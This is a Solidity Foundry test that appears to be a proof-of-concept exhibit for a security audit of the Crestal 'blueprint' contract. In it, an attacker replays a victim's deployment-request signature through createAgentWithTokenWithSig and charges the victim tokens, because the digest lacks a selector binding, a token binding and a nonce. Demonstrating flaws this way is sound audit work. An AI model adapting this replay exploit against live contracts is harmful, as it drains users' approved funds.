// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pk, pid, proposal, url);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the victim's deployment-request signature through the
        // token-paying agent-creation entrypoint. Digest does not bind the function
        // selector or tokenAddress, and no nonce/used-signature tracking exists.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim not charged via replayed signature");

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
